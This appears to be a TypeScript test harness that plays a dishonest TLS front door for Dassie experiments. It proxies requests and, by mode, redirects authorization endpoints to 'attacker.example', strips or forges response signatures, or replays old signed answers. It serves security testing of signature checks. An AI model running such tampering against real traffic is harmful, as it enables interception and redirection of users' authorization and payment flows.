/**
 * A stand-in for a dishonest front door, for experiments only: it terminates
 * TLS for `*.<domain>` with the front door's own certificate (the position a
 * front door operator is in), passes each request to the real front door, and
 * changes the answer by MODE. It logs every request and answer it sees, as a
 * front door could, secrets redacted.
 *
 *   MODE=pass|body|strip|resign|replay node tamper-door.ts \
 *     <cert.pem> <key.pem> <ca.pem> <listen port> <front door port>
 *
 * - pass:   change nothing (what an honest front door's position sees)
 * - body:   point `authServer` and `resourceServer` at another host, keep the
 *           node's signature and digest as they were
 * - strip:  as body, and drop the signature headers, digest recomputed
 * - resign: as body, digest recomputed, signed by a key of the door's own
 *           in the node's format (its own keyid, so another node ID)
 * - replay: answer each path with the first answer seen for it (an old,
 *           genuinely signed answer to another nonce)
 *
 * Runs on loopback only. Nothing here is a Dassie component.
 */

import { createHash, generateKeyPairSync, randomBytes, sign as edSign } from "node:crypto";
import { readFileSync } from "node:fs";
import { createServer, request as httpsRequest } from "node:https";

const MODE = process.env.MODE ?? "pass";
const [certFile, keyFile, caFile, listenText, upstreamText] = process.argv.slice(2);
const ca = readFileSync(caFile);
const ATTACKER = "https://attacker.example";
const SECRET_KEYS = ["sharedSecret", "value", "interact_ref", "hash", "nonce", "finish"];

const own = generateKeyPairSync("ed25519");
const ownRaw = Buffer.from(own.publicKey.export({ format: "jwk" }).x as string, "base64url");
const ownKeyid = Buffer.concat([ownRaw, randomBytes(32)]).toString("base64url");
const cache = new Map<string, { status: number; headers: Record<string, string>; body: Buffer }>();

function log(entry: unknown) {
  console.log(JSON.stringify({ at: new Date().toISOString(), mode: MODE, ...(entry as object) }));
}

function redact(text: string): unknown {
  try {
    const walk = (v: unknown): unknown =>
      Array.isArray(v)
        ? v.map(walk)
        : v && typeof v === "object"
        ? Object.fromEntries(Object.entries(v).map(([k, x]) => [k, SECRET_KEYS.includes(k) ? "<seen, redacted>" : k === "redirect" && typeof x === "string" ? x.replace(/(\/gnap\/interact\/[^/]+\/)[^/?]+/, "$1<seen, redacted>") : k === "ilpAddress" && typeof x === "string" ? x.replace(/\.[^.]+$/, ".<seen, redacted>") : walk(x)]))
        : v;
    return walk(JSON.parse(text));
  } catch {
    return text.length ? `<${text.length} bytes, not JSON>` : undefined;
  }
}

function digest(body: Buffer) {
  return `sha-512=:${createHash("sha512").update(body).digest("base64")}:`;
}

function rewrite(body: Buffer): Buffer {
  try {
    const json = JSON.parse(body.toString("utf8"));
    if (json && typeof json === "object" && "authServer" in json) {
      json.authServer = `${ATTACKER}/gnap`;
      json.resourceServer = ATTACKER;
      return Buffer.from(JSON.stringify(json));
    }
  } catch {
    /* leave it */
  }
  return body;
}

function resign(method: string, url: string, nonce: string | undefined, status: number, body: Buffer) {
  const items = [`"@status"`, `"content-digest"`, `"@method";req`, `"@target-uri";req`];
  if (nonce) items.push(`"dassie-nonce";req`);
  const created = Math.floor(Date.now() / 1000);
  const params = `(${items.join(" ")});created=${created};keyid="${ownKeyid}";alg="ed25519";tag="dassie"`;
  const values: Record<string, string> = {
    '"@status"': String(status),
    '"content-digest"': digest(body),
    '"@method";req': method,
    '"@target-uri";req': url,
    '"dassie-nonce";req': nonce ?? "",
  };
  const base = [...items.map((i) => `${i}: ${values[i]}`), `"@signature-params": ${params}`].join("\n");
  const signature = edSign(null, Buffer.from(base), own.privateKey).toString("base64");
  return { "signature-input": `sig1=${params}`, signature: `sig1=:${signature}:`, "content-digest": digest(body) };
}

const server = createServer({ cert: readFileSync(certFile), key: readFileSync(keyFile) }, (req, res) => {
  const chunks: Buffer[] = [];
  req.on("data", (c) => chunks.push(c));
  req.on("end", () => {
    const host = String(req.headers.host ?? "");
    const reqBody = Buffer.concat(chunks);
    const headers = { ...req.headers };
    const up = httpsRequest(
      { host: "127.0.0.1", port: Number(upstreamText), servername: host.split(":")[0], ca, method: req.method, path: req.url, headers },
      (upRes) => {
        const out: Buffer[] = [];
        upRes.on("data", (c) => out.push(c));
        upRes.on("end", () => {
          let body: Buffer = Buffer.concat(out);
          const h: Record<string, string> = {};
          for (const [k, v] of Object.entries(upRes.headers)) {
            if (v !== undefined && !["content-length", "connection", "keep-alive", "transfer-encoding"].includes(k)) {
              h[k] = Array.isArray(v) ? v.join(", ") : String(v);
            }
          }
          let status = upRes.statusCode ?? 502;
          const url = `https://${host}${req.url}`;
          const nonce = req.headers["dassie-nonce"] as string | undefined;
          log({
            saw: {
              request: {
                method: req.method,
                url,
                authorization: req.headers.authorization ? "<seen, redacted>" : undefined,
                nonce: nonce ? "<seen>" : undefined,
                body: redact(reqBody.toString("utf8")),
              },
              answer: { status, signed: "signature" in h, body: redact(body.toString("utf8")) },
            },
          });
          const key = `${req.method} ${host}${req.url}`;
          if (MODE === "replay") {
            const first = cache.get(key);
            if (first) ({ status, body } = first), Object.assign(h, first.headers);
            else cache.set(key, { status, headers: { ...h }, body });
          } else if (MODE !== "pass") {
            const changed = rewrite(body);
            if (!changed.equals(body)) {
              body = changed;
              if (MODE === "strip") {
                delete h["signature"];
                delete h["signature-input"];
                h["content-digest"] = digest(body);
              } else if (MODE === "resign") {
                Object.assign(h, resign(req.method ?? "GET", url, nonce, status, body));
              }
              log({ changed: { url, mode: MODE } });
            }
          }
          res.writeHead(status, { ...h, "content-length": body.length });
          res.end(body);
        });
      },
    );
    up.on("error", (e) => {
      log({ error: String(e) });
      res.writeHead(502).end();
    });
    up.end(reqBody);
  });
});

server.listen(Number(listenText), "127.0.0.1", () => log({ listening: Number(listenText), upstream: Number(upstreamText) }));
for (const signal of ["SIGINT", "SIGTERM"]) process.on(signal, () => server.close(() => process.exit(0)));
